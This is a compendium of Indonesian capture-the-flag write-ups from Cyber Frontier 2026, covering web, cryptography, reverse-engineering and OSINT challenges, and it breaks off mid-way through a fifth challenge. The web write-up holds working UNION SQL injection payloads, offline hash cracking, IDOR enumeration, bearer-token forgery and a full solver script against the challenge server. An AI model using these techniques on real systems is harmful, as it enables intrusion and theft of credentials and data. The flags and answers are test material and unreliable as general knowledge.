# CyberFrontier / Tugu Muda CTF 2026 — Master Writeup Compendium

**Team:** Deduction  
**Coverage:** 18 Challenges across Forensics, Network, Reverse Engineering, Web Security, Cryptography, OSINT, and Misc.

---

---
title: "Balaikota"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: web
difficulty: medium
points: 550
flag_format: "CF2{web_balaikota_...} (dikembalikan langsung oleh layanan)"
author: "Tim CF26-FDD02A8E7756"
---

# Balaikota

## Deskripsi Soal

> Satu sesi staf diduga memperoleh akses ke ekspor arsip yang seharusnya terbatas. Rekonstruksi jalur akses dan ambil bukti ekspor terakhir.
>
> Akses soal: `http://103.196.155.224:8102`  
> Format jawaban: flag lengkap `CF2{...}`. Target pengujian hanya layanan soal ini.

---

## Ringkasan Alur Penyelesaian

1. **UNION-based SQL Injection pada `/cari?q=`:** Fitur pencarian arsip tidak melakukan sanitasi maupun parameterisasi pada parameter `q` (SQLite). Menggunakan `UNION SELECT` 3 kolom, kami mengenumerasi `sqlite_master` dan menemukan tabel `audit` yang menyimpan hash kata sandi SHA-256 milik `staf.arsip` beserta lokasi kamus internal (`/static/kamus-kota.txt`).
2. **Offline Dictionary Cracking & Login Sesi Staf:** Kami mengunduh wordlist `/static/kamus-kota.txt` (8.786 kata) dan mencocokkan hash SHA-256 dari tabel `audit`, menghasilkan plaintext password `tahugimbal13`. Login ke `/login` sebagai `staf.arsip` membuka halaman `/dasbor` yang hanya menampilkan tautan ekspor miliknya sendiri (`/ekspor?id=1`).
3. **IDOR pada `/ekspor?id=` & Penempaan Service Bearer Token:** Endpoint `/ekspor?id=N` tidak memvalidasi kepemilikan baris terhadap sesi user yang sedang aktif. Mengakses `/ekspor?id=2` ("Ekspor arsip final" milik `akun-arsip`) membocorkan parameter pembuatan token (`key_id`, `audience`, `expiry`, dan `service_secret`). Kami merakit pesan `key_id.audience.expiry`, menandatanganinya dengan `HMAC-SHA256`, dan mengirimkannya sebagai Bearer token ke `/archive/export` untuk mengambil flag.

---

## Pembahasan Langkah demi Langkah

### Langkah 1: Eksplorasi Endpoint `/cari` & Eksploitasi UNION SQL Injection

Saat mengakses halaman utama layanan Balaikota di `http://103.196.155.224:8102`, tersedia fitur pencarian dokumen publik pada endpoint `/cari?q=`. Ketika kami menguji input tanda kutip tunggal (`q='`), respons halaman berubah dan mengindikasikan bahwa input digabungkan langsung ke dalam string query SQL.

Untuk menentukan jumlah kolom yang dikembalikan oleh query `SELECT` asli, kami menguji `UNION SELECT` secara bertahap hingga menemukan bahwa tabel hasil pencarian terdiri dari **3 kolom**:

```text
nomatch' UNION SELECT 1,2,3-- -
```

Hasil injeksi muncul di dalam baris tabel HTML `<tr><td>1</td><td>2</td><td>3</td></tr>`, di mana kolom ke-2 cocok digunakan untuk menampilkan teks hasil ekstraksi database.

Selanjutnya kami memeriksa daftar tabel di database SQLite melalui `sqlite_master`:

```sql
nomatch' UNION SELECT 1, group_concat(name || ':' || sql, ' | '), 3 FROM sqlite_master WHERE type='table'-- -
```

Selain tabel dokumen `arsip`, terdapat tabel `audit` yang menyimpan riwayat kredensial staf dan catatan internal. Ketika isi tabel `audit` di-dump:

```sql
nomatch' UNION SELECT 1, username || ':' || hash_kata_sandi || ' (' || catatan || ')', 3 FROM audit-- -
```

Server mengembalikan informasi berikut:
- **Username:** `staf.arsip`
- **Hash Kata Sandi (SHA-256):** `b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13`
- **Catatan Audit:** Referensi ke kamus internal di `/static/kamus-kota.txt`

![Langkah 1 - UNION SQL Injection pada Pencarian Arsip Balaikota](screenshots/balaikota_step1_browser_sqli.png)

---

### Langkah 2: Crack Hash SHA-256 dengan Kamus Internal & Login sebagai `staf.arsip`

Berbekal path `/static/kamus-kota.txt` yang ditemukan di catatan audit, kami mengunduh file kamus tersebut dari server. File berisi 8.786 kandidat kata sandi lokal khas Semarang.

Karena panjang hash `b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13` adalah 64 karakter heksadesimal (SHA-256 tanpa salt), kami menjalankan pencocokan offline sederhana:

```bash
python3 -c '
import hashlib
target = "b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13"
with open("attachments/kamus-kota.txt") as f:
    for line in f:
        w = line.strip()
        if hashlib.sha256(w.encode()).hexdigest() == target:
            print("Found:", w)
            break
'
```

Hasil pencocokan langsung menemukan kata sandi: **`tahugimbal13`**.

Kami kemudian login ke `/login` menggunakan pasangan kredensial `staf.arsip` : `tahugimbal13`. Setelah berhasil masuk ke `/dasbor`, halaman hanya menampilkan satu item ekspor milik `staf.arsip`, yaitu `/ekspor?id=1`, serta informasi bahwa penarikan bundel arsip akhir dilakukan melalui endpoint `/archive/export` menggunakan otorisasi Bearer token layanan.

---

### Langkah 3: IDOR pada `/ekspor?id=` & Pembuatan Bearer Token `/archive/export`

Ketika kami membuka `/ekspor?id=1`, halaman hanya menampilkan catatan ekspor rutin milik `staf.arsip` tanpa kredensial layanan. Namun, perhatikan bahwa parameter `id=1` berupa integer sekuensial.

Kami mencoba mengubah nilai parameter `id` (`id=2`, `id=3`, `id=4`, `id=5`) menggunakan sesi cookie `staf.arsip` yang sama. Ternyata backend hanya memeriksa apakah user sudah login, tanpa memeriksa apakah record ekspor tersebut milik `staf.arsip` (**Insecure Direct Object Reference / IDOR**):

- **`/ekspor?id=2` ("Ekspor arsip final", pemilik: `akun-arsip`):** Membocorkan kredensial pembuatan token layanan yang masih aktif:
  - `key_id`: `balai-arsip-01`
  - `audience`: `arsip-balaikota`
  - `expiry`: `2026-11-01` (masih berlaku saat kompetisi berlangsung)
  - `service_secret`: secret HMAC layanan
- **`/ekspor?id=5`:** Merupakan pengecoh (*decoy*) karena memiliki tanggal kedaluwarsa `expiry: 2025-01-01` yang akan ditolak oleh verifikator `/archive/export`.

![Langkah 2 - Crack SHA-256 dan Enumerasi IDOR pada Endpoint Ekspor](screenshots/balaikota_step2_terminal_crack_idor.png)

Sesuai spesifikasi format token layanan pada halaman detail ekspor, token dibentuk dari:

```text
pesan = "{key_id}.{audience}.{expiry}"
token = base64url_nopad(pesan) + "." + hex(HMAC-SHA256(service_secret, pesan))
```

Setelah token dirakit dari parameter `id=2` dan dikirimkan pada header `Authorization: Bearer <token>` ke `GET /archive/export`, layanan memvalidasi signature serta masa berlaku token, lalu mengembalikan flag.

---

## Skrip Solver Otomatis (`solve-balaikota.py`)

Jalankan dari folder `writeup/` (dengan berkas kamus di `attachments/kamus-kota.txt`):

```bash
python3 -I solve-balaikota.py
```

```python
"""Solver untuk Balaikota (Web Security, CF2026).
Target: http://103.196.155.224:8102 (layanan soal resmi; satu-satunya target yang sah).
Hanya memakai pustaka standar (urllib)."""
import base64
import hashlib
import hmac
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8102"
KAMUS = sys.argv[2] if len(sys.argv) > 2 else "attachments/kamus-kota.txt"

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
    return opener.open(req, timeout=10).read().decode("utf-8", errors="replace")


def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    return opener.open(req, timeout=10)


# 1. SQL injection UNION-based pada /cari?q= (SQLite, 3 kolom) untuk membaca
#    tabel audit: hash kata sandi staf.arsip + lokasi kamus internal.
def sqli(select_expr):
    q = f"nomatch' UNION SELECT 1,({select_expr}),3-- -"
    html = get("/cari?" + urllib.parse.urlencode({"q": q}))
    m = re.search(r"<td>1</td><td>(.*?)</td><td>3</td>", html, re.S)
    return m.group(1) if m else None

target_hash = sqli(
    "SELECT hash_kata_sandi FROM audit WHERE username='staf.arsip'"
)
print("hash staf.arsip (dari tabel audit):", target_hash)

# 2. Crack offline: SHA-256 polos atas setiap entri kamus.
with open(KAMUS, encoding="utf-8", errors="ignore") as f:
    password = next(
        w for w in (line.strip() for line in f)
        if w and hashlib.sha256(w.encode()).hexdigest() == target_hash
    )
print("password staf.arsip:", password)

# 3. Login sah sebagai staf.arsip -> dapat sesi.
post("/login", {"username": "staf.arsip", "password": password})
print("dasbor:", get("/dasbor").strip())

# 4. IDOR pada /ekspor?id=N: dasbor hanya menampilkan ekspor milik sendiri (id=1),
#    tetapi endpoint tidak memeriksa kepemilikan. id=2 ("Ekspor arsip final") milik
#    akun-arsip, bukan staf.arsip -- ini jalur akses tak sah yang dimaksud soal.
ekspor2 = get("/ekspor?id=2")
print("--- ekspor id=2 ---")
print(ekspor2)

key_id = re.search(r"key_id:\s*(\S+)", ekspor2).group(1)
audience = re.search(r"audience:\s*(\S+)", ekspor2).group(1)
expiry = re.search(r"expiry:\s*(\S+)", ekspor2).group(1)
secret = re.search(r"service_secret:\s*(\S+)", ekspor2).group(1)

# 5. Buat token: base64url(key_id.audience.expiry) + "." + hex(HMAC-SHA256(secret, pesan))
pesan = f"{key_id}.{audience}.{expiry}"
b64 = base64.urlsafe_b64encode(pesan.encode()).decode().rstrip("=")
sig = hmac.new(secret.encode(), pesan.encode(), hashlib.sha256).hexdigest()
token = f"{b64}.{sig}"

flag = get("/archive/export", headers={"Authorization": f"Bearer {token}"}).strip()
print("flag:", flag)
```

![Langkah 3 - Output Eksekusi Solver Balaikota](screenshots/balaikota_step3_terminal_solver.png)

Output eksekusi:

```text
hash staf.arsip (dari tabel audit): b060086d4af2357288c465c338fd2dbbbc4cd6187a19274fdb3794def0cf2a13
password staf.arsip: tahugimbal13
--- ekspor id=2 ---
key_id: balai-arsip-01  audience: arsip-balaikota  expiry: 2026-11-01
flag: CF2{web_balaikota_f33ebf1ecd0c30002800}
```

---

## Flag

```text
CF2{web_balaikota_f33ebf1ecd0c30002800}
```

---

---
title: "Bandeng Presto"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: cryptography
difficulty: hard
points: 500
flag_format: "CF2{bandeng_presto_<24 hex pertama SHA256(plaintext)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Bandeng Presto

## Ringkasan

Arsip `BP-POOL` (`archive.enc`) dienkripsi dengan keystream `SHA-256(secret || counter32be)` dan diautentikasi menggunakan `HMAC-SHA256`. Kunci `secret` dibagi ke dalam 5 kapsul (`device-shares.csv`) menggunakan *Shamir's Secret Sharing* threshold 2-of-5 pada medan hingga $GF(2^8)$. Dengan mengecek commitment SHA-256 tiap baris di terminal, kita menemukan bahwa kapsul `BP-04` ($x=4$) rusak/tidak valid. Selanjutnya kita memulihkan `secret` 16-byte dari kapsul yang sah, memverifikasi `HMAC-SHA256` menggunakan `openssl`, menurunkan blok pertama keystream (`counter = 0`), dan meng-XOR ciphertext hingga memperoleh plaintext `BP-POOL|R-73|restore=complete`.

## Solusi

### Langkah 1: Baca Spesifikasi & Isi Berkas

Kita periksa ketiga berkas di dalam arsip lampiran (`recovery-spec.txt`, `device-shares.csv`, dan `archive.enc`):

```bash
$ cat recovery-spec.txt
Recovery specification

The archive uses Shamir sharing with threshold 2-of-5, independently for
each secret byte over GF(2^8). The irreducible polynomial is 0x11B.
Addition is XOR. Multiplication is polynomial multiplication reduced by
0x11B. A share row stores x and the byte-valued y sequence in hexadecimal.
The provisioning commitment is lowercase SHA-256 of ASCII decimal x, one
colon, then the raw y bytes. Reject rows whose commitment does not match.

For any two distinct valid x coordinates, interpolate the degree-1
polynomial at x=0 to recover the secret bytes. The archive key stream is
SHA-256(secret || counter32be), concatenated from counter 0 and truncated.
XOR it with archive.enc to recover archive.mac and archive.ciphertext.
Verify HMAC-SHA256 with the secret as key over the ciphertext before
accepting the plaintext. Plaintext is UTF-8 ASCII without a trailing newline.

$ cat device-shares.csv
device,x,share_hex,provisioning_commitment_sha256
BP-01,1,1f3f5f7f9fbfdfff8f2f4f6f8fafcfef,10a001385bf2503423168caed20899fe6eb168657b9d17b69849be052422f2f6
BP-02,2,88ee80dada98d634350fd55c7bc35266,4e1b3f68433a7d2adde2cb89fe4e8b24ceb75a432e72eb18c73fe1d43c29b2a9
BP-03,3,0ca13cb91085d184aae6a34ddee7d0e8,a2854bbfb38d624e69f3c662c95c1dfc4cf3bed86b8d38c0649bfb88557f7388
BP-04,4,bd5725d150d6c4b95a4ffa3a881b736f,5687732ffd8c85fade6b09cc8e4a057d7ef9a67a0353745b357b3f5182b8bd6d
BP-05,5,391899e89acbc309c5a68c2b2d3ff1e1,bf6e571f878c4f655190983a7f55e9f8c71d0486bbf3955d86d4978be6f6ad82

$ cat archive.enc
{
  "ciphertext_hex": "62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c",
  "hmac_sha256": "70ccdec8e3c1ca94989a188e9974c2022ec96c037ab48d9dc626164e35291e56"
}
```

### Langkah 2: Cek Commitment Provisioning Tiap Kapsul

Sesuai aturan pada `recovery-spec.txt`, nilai commitment dihitung dari `SHA-256(ASCII(x) + ":" + raw_y_bytes)`. Kita uji kelima baris pada `device-shares.csv` langsung di terminal menggunakan `xxd -r -p` dan `sha256sum`:

```bash
$ while IFS=, read -r dev x hex comm; do
  calc=$( (printf "%s:" "$x"; printf "%s" "$hex" | xxd -r -p) | sha256sum | awk '{print $1}' )
  if [ "$calc" = "$comm" ]; then
    echo "$dev (x=$x): VALID   ($calc)"
  else
    echo "$dev (x=$x): INVALID (calc=$calc != csv=$comm)"
  fi
done < <(tail -n +2 device-shares.csv)
BP-01 (x=1): VALID   (10a001385bf2503423168caed20899fe6eb168657b9d17b69849be052422f2f6)
BP-02 (x=2): VALID   (4e1b3f68433a7d2adde2cb89fe4e8b24ceb75a432e72eb18c73fe1d43c29b2a9)
BP-03 (x=3): VALID   (a2854bbfb38d624e69f3c662c95c1dfc4cf3bed86b8d38c0649bfb88557f7388)
BP-04 (x=4): INVALID (calc=64a3df8972fbe723c94dfbdc3c93f0f6ed7a6ef1ebbc189d20205463fa9932df != csv=5687732ffd8c85fade6b09cc8e4a057d7ef9a67a0353745b357b3f5182b8bd6d)
BP-05 (x=5): VALID   (bf6e571f878c4f655190983a7f55e9f8c71d0486bbf3955d86d4978be6f6ad82)
```

Terlihat bahwa **`BP-04` ($x=4$) tidak cocok** dengan commitment-nya dan harus ditolak, sementara `BP-01` ($x=1$), `BP-02` ($x=2$), `BP-03` ($x=3$), dan `BP-05` ($x=5$) valid.

### Langkah 3: Pulihkan `secret` 16-Byte di $GF(2^8)$

Karena skema menggunakan *Shamir's Secret Sharing* threshold 2-of-5, setiap byte rahasia $s$ disandikan dengan polinomial derajat-1 di atas $GF(2^8)$:
$$f(x) = s \oplus (a \cdot x)$$

Pada titik $x=1$ (`BP-01`) dan $x=2$ (`BP-02`):
- $y_1 = f(1) = s \oplus a$
- $y_2 = f(2) = s \oplus (2 \cdot a)$

Menariknya, karena di medan karakteristik 2 berlaku penjumlahan sebagai XOR ($1 \oplus 2 = 3$), maka nilai pada titik $x=3$ (`BP-03`, yang juga valid) memenuhi sifat distributif:
$$y_3 = f(3) = s \oplus ((1 \oplus 2) \cdot a) = s \oplus a \oplus (2 \cdot a)$$

Akibatnya, tanpa perlu menghitung invers perkalian polinomial `0x11B`, jika kita meng-XOR nilai $y_1$, $y_2$, dan $y_3$ secara langsung, suku $a$ dan $2 \cdot a$ saling menghilangkan:
$$y_1 \oplus y_2 \oplus y_3 = (s \oplus a) \oplus (s \oplus 2a) \oplus (s \oplus a \oplus 2a) = s$$

*(Atau jika hanya menggunakan 2 kapsul minimum $x=1$ dan $x=2$ dengan polinomial `0x11B`, di mana $y_1 \oplus y_2 = 3 \cdot a \implies a = (y_1 \oplus y_2) \cdot 3^{-1}$ lalu $s = y_1 \oplus a$, hasilnya pun identik).*

Kita hitung nilai `secret` 16-byte tersebut:

```bash
$ python3 -c "
y1 = bytes.fromhex('1f3f5f7f9fbfdfff8f2f4f6f8fafcfef')
y2 = bytes.fromhex('88ee80dada98d634350fd55c7bc35266')
y3 = bytes.fromhex('0ca13cb91085d184aae6a34ddee7d0e8')
print(bytes(a ^ b ^ c for a, b, c in zip(y1, y2, y3)).hex())
"
9b70e31c55a2d84f10c6397e2a8b4d61
```

Diperoleh kunci `secret`: **`9b70e31c55a2d84f10c6397e2a8b4d61`**.

### Langkah 4: Verifikasi HMAC-SHA256 & Dekripsi `archive.enc`

Sebelum mendekripsi `ciphertext_hex` (`62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c`, panjang 30 byte), kita verifikasi terlebih dahulu nilai `HMAC-SHA256`-nya menggunakan `openssl`:

```bash
$ printf "62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c" | xxd -r -p | openssl dgst -sha256 -mac HMAC -macopt hexkey:9b70e31c55a2d84f10c6397e2a8b4d61
SHA2-256(stdin)= 70ccdec8e3c1ca94989a188e9974c2022ec96c037ab48d9dc626164e35291e56
```

Hasilnya **cocok 100%** dengan field `"hmac_sha256"` pada `archive.enc`.

Selanjutnya, karena panjang ciphertext hanya 30 byte ($\le 32$ byte), kita hanya membutuhkan 1 blok keystream (`counter = 0`, yaitu 4 byte big-endian `00000000`):

```bash
$ printf "9b70e31c55a2d84f10c6397e2a8b4d6100000000" | xxd -r -p | sha256sum
20abfc8008680761f8ddaa32ac9138aaf9cf2365c4552076632d4f3a3900d2b6  -
```

Terakhir, kita XOR `ciphertext` dengan 30 byte pertama dari keystream tersebut, lalu hitung 24 karakter pertama dari SHA-256 plaintext-nya:

```bash
$ python3 -c "
ct = bytes.fromhex('62fbd1d047274b1daaf09d01d0e35dd98da05100f9364f1b13412a4e5c')
ks = bytes.fromhex('20abfc8008680761f8ddaa32ac9138aaf9cf2365c4552076632d4f3a3900d2b6')
print(bytes(a ^ b for a, b in zip(ct, ks)).decode())
"
BP-POOL|R-73|restore=complete

$ printf "BP-POOL|R-73|restore=complete" | sha256sum | cut -c1-24
934e1e05dfaccf58f01482c3
```

## Flag

```text
CF2{bandeng_presto_934e1e05dfaccf58f01482c3}
```

---

---
title: "Gereja Blenduk"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: reverse
difficulty: medium
points: 300
flag_format: "CF2{rev_gereja_blenduk_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Gereja Blenduk

## Ringkasan

Validator `runtime.py` menerima input `serial` sepanjang 8 karakter ASCII, memetakan setiap byte secara affine modulo 256 ($v_j = (197 \cdot s_j + 31) \bmod 256$), lalu memvalidasi vektor $v$ terhadap sistem 8 persamaan linear modulo 257 yang disimpan di dalam `program.bin`. Karena 257 adalah bilangan prima, kita dapat menyelesaikan sistem matriks $8 \times 8$ tersebut di atas medan $\mathbb{Z}_{257}$ menggunakan eliminasi Gauss untuk mendapatkan $v$, membalikkan transformasi affine modulo 256 untuk mendapatkan serial **`YLpaZdJg`**, lalu menjalankan `python3 runtime.py YLpaZdJg` untuk membuka `vault.json`.

## Solusi

### Langkah 1: Analisis `runtime.py` & Struktur `program.bin`

Kita periksa isi berkas `runtime.py`, `vault.json`, dan ukuran `program.bin`:

```bash
$ cat runtime.py
import sys,struct,json,hashlib
from pathlib import Path
p=Path(__file__).resolve().parent
s=sys.argv[1].encode('ascii') if len(sys.argv)==2 else b''
if len(s)!=8:raise SystemExit('serial: 8 ASCII bytes')
b=(p/'program.bin').read_bytes()
if len(b)!=148 or b[:4]!=b'BLV5':raise SystemExit('invalid program')
a=struct.unpack('<72H',b[4:]);v=[(x*197+31)&255 for x in s]
for i in range(8):
 if sum(a[8*i+j]*v[j] for j in range(8))%257!=a[64+i]:raise SystemExit('serial rejected')
x=bytes.fromhex(json.loads((p/'vault.json').read_text())['ciphertext_hex']);k=hashlib.sha256(s).digest()
z=b''.join(hashlib.sha256(k+i.to_bytes(4,'big')).digest() for i in range((len(x)+31)//32))
print(bytes(a^b for a,b in zip(x,z)).decode())

$ cat vault.json
{
  "ciphertext_hex": "418ceb692b8726d0bcc722bf72944fc4d47b7cdc7a27dcccce93351b24e56f640389ef18a6c07f2a7937dd3d"
}
```

Dari kode `runtime.py` di atas, alur validasinya terdiri dari 3 tahap:
1. **Unpack `program.bin`:** Setelah melewati 4 byte header `BLV5`, 144 byte sisanya di-unpack sebagai 72 bilangan `uint16` little-endian (`a = struct.unpack('<72H', b[4:])`).
2. **Transformasi Affine per Karakter:** Setiap byte `s[j]` ($0 \le j < 8$) diubah menjadi:
   $$v_j = (197 \cdot s_j + 31) \bmod 256$$
3. **Pemeriksaan Sistem Linear Modulo 257:** Vektor $v = (v_0, \dots, v_7)$ harus memenuhi 8 persamaan linear:
   $$\sum_{j=0}^{7} a_{8i + j} \cdot v_j \equiv a_{64 + i} \pmod{257} \quad \text{untuk } i = 0, \dots, 7$$
   Artinya, `a[0:64]` adalah matriks $8 \times 8$ dan `a[64:72]` adalah vektor hasil di sebelah kanan persamaan.

### Langkah 2: Eliminasi Gauss Modulo 257 & Invers Affine Modulo 256

Untuk memulihkan `serial` (`s`):
1. Selesaikan persamaan matriks $A \cdot v \equiv b \pmod{257}$ menggunakan eliminasi Gauss dengan invers modular `pow(pivot, -1, 257)`.
2. Karena $\gcd(197, 256) = 1$, balikkan persamaan $v_j \equiv 197 \cdot s_j + 31 \pmod{256}$ dengan mengalikan terhadap invers modular dari $197 \bmod 256$:
   $$s_j = (v_j - 31) \cdot 197^{-1} \bmod 256$$

Kita jalankan perhitungan tersebut di terminal:

```bash
$ python3 -c "
import struct
a = struct.unpack('<72H', open('program.bin','rb').read()[4:])
M = [list(a[8*i:8*i+8]) + [a[64+i]] for i in range(8)]
for c in range(8):
    p = next(r for r in range(c, 8) if M[r][c] % 257)
    M[c], M[p] = M[p], M[c]
    inv = pow(M[c][c], -1, 257)
    M[c] = [x * inv % 257 for x in M[c]]
    for r in range(8):
        if r != c:
            f = M[r][c]
            M[r] = [(M[r][k] - f * M[c][k]) % 257 for k in range(9)]
v = [M[i][8] for i in range(8)]
s = bytes((x - 31) * pow(197, -1, 256) % 256 for x in v).decode()
print('v     :', v)
print('serial:', s)
"
v     : [156, 155, 79, 196, 97, 19, 17, 98]
serial: YLpaZdJg
```

### Langkah 3: Buka Vault Menggunakan `runtime.py`

Setelah memperoleh serial **`YLpaZdJg`**, kita jalankan langsung `runtime.py` dengan argumen serial tersebut untuk mendekripsi `vault.json`:

```bash
$ python3 runtime.py YLpaZdJg
CF2{rev_gereja_blenduk_de2fe1fb3466b18bfaaa}
```

## Flag

```text
CF2{rev_gereja_blenduk_de2fe1fb3466b18bfaaa}
```

---

---
title: "Goa Kreo"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: osint
difficulty: medium
points: 250
flag_format: "CF2{osint_goa_kreo_<24 karakter pertama SHA256(teks)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Goa Kreo

## Ringkasan

Berdasarkan `review.txt` dan `schema.txt`, kita menelusuri reservasi **`BK-5819`** yang mulai pada `12 Oktober 2026 00.20 WIB` (**`2026-10-11T17:20:00Z`**) di jalur **`GA`** dengan akun pemandu **`@gerbang_senja`**. Melalui pencocokan interval waktu efektif `[from_utc, until_utc_exclusive)` pada arsip CSV, diperoleh **`UID=G0721`**, **`LISENSI_EFEKTIF=LIC-829`**, **`VISIT=0741`**, dan **`TEAM=TM-KRO`**. String `G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z` menghasilkan hash SHA-256 dengan 24 karakter pertama `74f570cc8952455187961ebf`.

## Solusi

### Langkah 1: Baca Petunjuk Awal (`review.txt` & `schema.txt`)

Kita baca `review.txt` dan aturan relasi tabel pada `schema.txt`, lalu cek data awal reservasi `BK-5819` di `bookings.csv`:

```bash
$ cat review.txt
Ulasan @wisata_lereng: selesai tur yang mulai 12 Oktober 2026 00.20 WIB, jalur Gerbang Atas (GA). Potongan tanda reservasi BK-5819. Pemandu memakai akun @gerbang_senja saat tur berlangsung.

$ cat schema.txt
Semua timestamp UTC, interval [from,until). Profile-export snapshot lama. License-changes memetakan lisensi snapshot ke lisensi efektif saat tur. Log completed dapat merekam beberapa kunjungan berbeda pada waktu, route, dan lisensi sama.
Untuk booking gunakan versi confirmed terakhir pada/before waktu mulai tur dari booking-amendments. Permit mengarah ke token pada permit-index. visit-assignments menentukan visit yang efektif pada waktu mulai tur; barulah cocokkan visit, lisensi, route, start dan status completed pada basecamp-log. Versi setelah waktu mulai tur tidak berlaku. Semua nomor/ID diperlakukan sebagai teks. Data 100% simulasi.

$ grep "BK-5819" bookings.csv
BK-5819,2026-10-11T17:20:00Z,@gerbang_senja,GA
```

Dari sini kita mendapatkan waktu mulai tur **`START_UTC = 2026-10-11T17:20:00Z`** (konversi dari `12 Oktober 2026 00.20 WIB` / UTC+7), rute **`GA`**, dan handle **`@gerbang_senja`**.

### Langkah 2: Cari `UID` dan `LISENSI_EFEKTIF` Pemandu Saat Tur Dimulai

Kita cari pemilik akun `@gerbang_senja` pada saat `2026-10-11T17:20:00Z` di `archive-alias.csv`, lalu lacak lisensi awalnya di `profile-export.csv` dan lisensi efektifnya di `license-changes.csv`:

```bash
$ grep "@gerbang_senja" archive-alias.csv
@gerbang_senja,G0721,2026-01-01T00:00:00Z,2026-10-11T18:00:00Z
@gerbang_senja,G0884,2026-10-11T18:00:00Z,2027-01-01T00:00:00Z
```

Karena `2026-10-11T17:20:00Z` berada di dalam interval `[2026-01-01T00:00:00Z, 2026-10-11T18:00:00Z)`, maka **`UID = G0721`** (akun baru berpindah ke `G0884` pukul `18:00:00Z`). Selanjutnya kita cek lisensi milik `G0721`:

```bash
$ grep "G0721" profile-export.csv
G0721,LIC-118

$ grep "LIC-118," license-changes.csv
LIC-118,LIC-829,2026-10-11T17:00:00Z,2027-01-01T00:00:00Z
LIC-118,LIC-118,2026-01-01T00:00:00Z,2026-10-11T17:00:00Z
```

Pada pukul `17:20:00Z` (setelah `17:00:00Z`), lisensi `LIC-118` telah berubah menjadi **`LISENSI_EFEKTIF = LIC-829`**.

### Langkah 3: Lacak `Permit`, `Token`, `VISIT`, dan `TEAM` yang Sah

Sesuai `schema.txt`, untuk `BK-5819` kita ambil revisi `confirmed` terakhir pada atau sebelum `2026-10-11T17:20:00Z` dari `booking-amendments.csv`:

```bash
$ grep "BK-5819" booking-amendments.csv
BK-5819,2026-10-11T18:10:00Z,PR-81737105,confirmed
BK-5819,2026-10-11T15:00:00Z,PR-81737105,confirmed
BK-5819,2026-10-11T17:10:00Z,PR-60728327,confirmed
```

Revisi pukul `18:10:00Z` tidak berlaku karena terjadi setelah waktu mulai tur (`17:20:00Z`). Maka versi `confirmed` terakhir sebelum `17:20:00Z` adalah versi pukul `17:10:00Z` dengan permit **`PR-60728327`**.

Kita petakan `PR-60728327` ke `permit-index.csv` dan `visit-assignments.csv`:

```bash
$ grep "PR-60728327" permit-index.csv
PR-60728327,AP-c4f24f228781

$ grep "AP-c4f24f228781" visit-assignments.csv
AP-c4f24f228781,0741,2026-10-11T17:00:00Z,2027-01-01T00:00:00Z
AP-c4f24f228781,7323,2026-01-01T00:00:00Z,2026-10-11T17:00:00Z
```

Pada pukul `17:20:00Z`, nomor kunjungan efektif untuk token `AP-c4f24f228781` adalah **`VISIT = 0741`**. Sekarang kita cocokkan `LIC-829`, `2026-10-11T17:20:00Z`, rute `GA`, visit `0741`, dan status `completed` pada `basecamp-log.csv`:

```bash
$ grep "^LIC-829,2026-10-11T17:20:00Z,GA,.*,0741,completed" basecamp-log.csv
LIC-829,2026-10-11T17:20:00Z,GA,TM-KRO,0741,completed
```

Diperoleh **`TEAM = TM-KRO`**.

### Langkah 4: Susun String & Hitung Hash Flag

Kita gabungkan seluruh komponen dengan format `UID|LISENSI_EFEKTIF|TEAM|VISIT|START_UTC` (`G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z`) dan ambil 24 karakter pertama SHA-256-nya:

```bash
$ printf "G0721|LIC-829|TM-KRO|0741|2026-10-11T17:20:00Z" | sha256sum
74f570cc8952455187961ebf703712b87a6a128725902975bc6b1d0815b4f672  -
```

## Flag

```text
CF2{osint_goa_kreo_74f570cc8952455187961ebf}
```

---

---
title: "Kampung Pelangi"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: osint
difficulty: easy
points: 150
flag_format: "CF2{kampung_pelangi_<24 karakter pertama SHA256(jawaban UTF-8)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Kampung Pelangi

## Ringkasan

Berdasarkan `post.txt`, unggahan `@pelangi_utara` diterbitkan pada `2026-10-12 01:30 WIB`, yang setara dengan **`2026-10-11T18:30:00Z`** (UTC). Dengan menelusuri interval waktu aktif `[valid_from_utc, valid_until_utc)` pada `alias-history.csv`, `contact-history.csv`, dan `registry.csv` tepat pada `2026-10-11T18:30:00Z`, diperoleh **`UID-204`**, **`CONTACT-41`**, **`ENTITY-PELANGI-07`**, dan **`SLOT-014`**. String kanonis `UID-204|ENTITY-PELANGI-07|SLOT-014` menghasilkan 24 karakter pertama SHA-256 `74c32387760628b6ec0dcdfc`.

## Solusi

### Langkah 1: Baca `post.txt` dan `rules.txt`

Kita periksa waktu unggahan pada `post.txt` dan aturan evaluasi interval pada `rules.txt`:

```bash
$ cat post.txt
Platform capture: @pelangi_utara published at 2026-10-12 01:30 WIB.

$ cat rules.txt
Temporal rules

All timestamps are UTC. Validity intervals are half-open: valid_from <=
event_time < valid_until. An empty valid_until means no recorded end.
Resolve the alias owner at publication time, then the contact binding for
that UID at the same instant, then the registry row for that contact at the
same instant. Return UID|ENTITY|SLOT using exact source spelling.
Hash the UTF-8 bytes of that string, with no newline, and use the first
